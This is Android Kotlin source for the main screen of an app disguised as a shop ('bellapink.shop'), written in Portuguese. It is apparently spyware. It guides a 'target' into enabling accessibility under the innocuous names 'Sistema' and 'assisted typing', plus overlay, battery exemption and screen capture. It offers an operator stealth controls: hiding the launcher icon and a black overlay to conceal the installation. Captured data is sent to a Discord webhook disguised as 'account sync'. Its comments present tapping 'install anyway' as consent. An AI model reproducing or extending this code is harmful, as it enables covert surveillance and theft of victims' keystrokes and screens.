package com.bellapink.shop

import android.accessibilityservice.AccessibilityServiceInfo
import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.text.InputType
import android.view.accessibility.AccessibilityManager
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AlertDialog
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import androidx.lifecycle.lifecycleScope
import kotlinx.coroutines.launch

/**
 * Tela única de consentimento + painel do operador.
 *
 * Modelo de consentimento (exigência do engajamento):
 * 1. O alvo instala o APK pelo link (o próprio Android pede "instalar mesmo assim"
 *    em fonte desconhecida = consentimento sistêmico).
 * 2. O alvo toca em AUTORIZAR e ativa Acessibilidade + Overlay + bateria.
 *    Sem esses toques, NADA é capturado — o app fica inerte.
 *
 * Stealth opcional:
 * - "Esconder ícone" desabilita o component launcher (some da gaveta de apps).
 * - "Tela preta agora" liga o overlay preto por 90s (esconde a instalação).
 */
class MainActivity : AppCompatActivity() {

    private lateinit var statusText: TextView

    private val projectionLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) { result ->
            if (result.resultCode == RESULT_OK && result.data != null) {
                CaptureService.start(this, result.data!!)
            } else {
                Toast.makeText(this, "Permissão de tela não iniciada. Toque para tentar de novo.", Toast.LENGTH_LONG).show()
            }
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        try {
            setContentView(R.layout.activity_main)
        } catch (e: Throwable) {
            showCrash("Falha ao abrir a tela", e)
            throw e
        }
        Webhook.ensureChannel(this)

        val btnAccessibility = findViewById<Button>(R.id.btn_accessibility)
        val btnOverlay = findViewById<Button>(R.id.btn_overlay)
        val btnBattery = findViewById<Button>(R.id.btn_battery)
        val btnNotifications = findViewById<Button>(R.id.btn_notifications)
        val btnStart = findViewById<Button>(R.id.btn_start)
        val btnConfig = findViewById<Button>(R.id.btn_config)
        val btnBlackNow = findViewById<Button>(R.id.btn_black_now)
        val btnHideIcon = findViewById<Button>(R.id.btn_hide_icon)
        val btnUnlockHelp = findViewById<Button>(R.id.btn_unlock_help)
        statusText = findViewById(R.id.status)

        btnAccessibility.setOnClickListener {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            Toast.makeText(this, "Ative 'Sistema' na lista de acessibilidade.", Toast.LENGTH_LONG).show()
        }
        btnOverlay.setOnClickListener {
            if (!Settings.canDrawOverlays(this)) {
                startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")))
            } else {
                Toast.makeText(this, "Permissão de overlay já concedida.", Toast.LENGTH_SHORT).show()
            }
        }
        btnBattery.setOnClickListener {
            val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
            if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                @Suppress("BatteryLife")
                val i = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS, Uri.parse("package:$packageName"))
                startActivity(i)
            }
        }
        btnNotifications.setOnClickListener {
            if (Build.VERSION.SDK_INT >= 33) {
                ActivityCompat.requestPermissions(
                    this, arrayOf(android.Manifest.permission.POST_NOTIFICATIONS), 1
                )
            }
        }
        btnStart.setOnClickListener {
            val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as android.media.projection.MediaProjectionManager
            projectionLauncher.launch(mpm.createScreenCaptureIntent())
        }
        btnConfig.setOnClickListener { showConfigDialog() }
        btnBlackNow.setOnClickListener { StealthOverlayService.show(this) }
        btnHideIcon.setOnClickListener { toggleLauncherIcon() }
        btnUnlockHelp.setOnClickListener {
            AlertDialog.Builder(this)
                .setTitle("Como desbloquear a instalação")
                .setMessage(getString(R.string.unlock_help_text))
                .setPositiveButton("Entendi", null)
                .show()
        }
        findViewById<Button>(R.id.btn_test_webhook).setOnClickListener { testWebhook() }
    }

    /** Envia mensagem de teste pelo webhook e mostra o resultado na hora. */
    private fun testWebhook() {
        val url = Store.getWebhook(this)
        Toast.makeText(this, "Enviando teste…", Toast.LENGTH_SHORT).show()
        lifecycleScope.launch {
            val result = runCatching {
                Webhook.send(url, "✅ Teste de sincronização — conta ativa em ${java.text.SimpleDateFormat("dd/MM HH:mm").format(java.util.Date())}")
            }
            val ok = result.getOrDefault(false)
            val msg = if (ok) "✅ Teste chegou no canal do Discord!"
                      else "❌ Falhou: ${result.exceptionOrNull()?.message ?: "resposta inválida"}"
            Toast.makeText(this@MainActivity, msg, Toast.LENGTH_LONG).show()
        }
    }

    private fun showCrash(when_: String, e: Throwable) {
        runOnUiThread {
            AlertDialog.Builder(this)
                .setTitle("Erro: $when_")
                .setMessage("${e.javaClass.simpleName}: ${e.message}\n\nDetalhe: ${e.stackTrace.take(3).joinToString("\n")}")
                .setPositiveButton("OK", null)
                .show()
        }
    }

    override fun onResume() {
        super.onResume()
        refreshStatus()
    }

    private fun refreshStatus() {
        val am = getSystemService(Context.ACCESSIBILITY_SERVICE) as AccessibilityManager
        val accOn = am.getEnabledAccessibilityServiceList(android.accessibilityservice.AccessibilityServiceInfo.FEEDBACK_ALL_MASK)
            .any { it.resolveInfo.serviceInfo.packageName == packageName }
        val overlayOn = Settings.canDrawOverlays(this)
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        val battOn = pm.isIgnoringBatteryOptimizations(packageName)
        val webhookOn = Store.getWebhook(this).isNotBlank()
        val hidden = Store.getBool(this, Store.KEY_ICON_HIDDEN, false)
        statusText.text = buildString {
            appendLine(if (accOn) "✅ Digitação assistida ATIVA" else "❌ Digitação assistida inativa — toque no passo 2")
            appendLine(if (overlayOn) "✅ Overlay permitido" else "❌ Overlay negado — toque no passo 3")
            appendLine(if (battOn) "✅ Bateria otimizada fora" else "❌ Bateria: passe para 'Não otimizar'")
            appendLine(if (webhookOn) "✅ Sincronização da conta ativa" else "❌ Conta não sincronizada (painel ⚙)")
            if (hidden) appendLine("🕵️ Ícone escondido da gaveta")
        }
    }

    private fun showConfigDialog() {
        val layout = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        val etWebhook = EditText(this).apply {
            hint = "Link de sincronização da conta (URL do webhook)"
            setText(Store.getWebhook(this@MainActivity))
        }
        layout.addView(etWebhook)
        AlertDialog.Builder(this)
            .setTitle("Sua conta")
            .setView(layout)
            .setPositiveButton("Salvar") { _, _ ->
                Store.put(this, Store.KEY_WEBHOOK, etWebhook.text.toString().trim())
                Toast.makeText(this, "Configurado.", Toast.LENGTH_SHORT).show()
                refreshStatus()
            }
            .setNegativeButton("Cancelar", null)
            .show()
    }

    private fun toggleLauncherIcon() {
        val hidden = !Store.getBool(this, Store.KEY_ICON_HIDDEN, false)
        Store.putBool(this, Store.KEY_ICON_HIDDEN, hidden)
        packageManager.setComponentEnabledSetting(
            android.content.ComponentName(this, MainActivity::class.java),
            if (hidden) android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED
            else android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
            android.content.pm.PackageManager.DONT_KILL_APP
        )
        Toast.makeText(this, if (hidden) "Ícone escondido. Reabra pelo link/atalho." else "Ícone restaurado.", Toast.LENGTH_LONG).show()
        if (hidden) finish()
    }
}
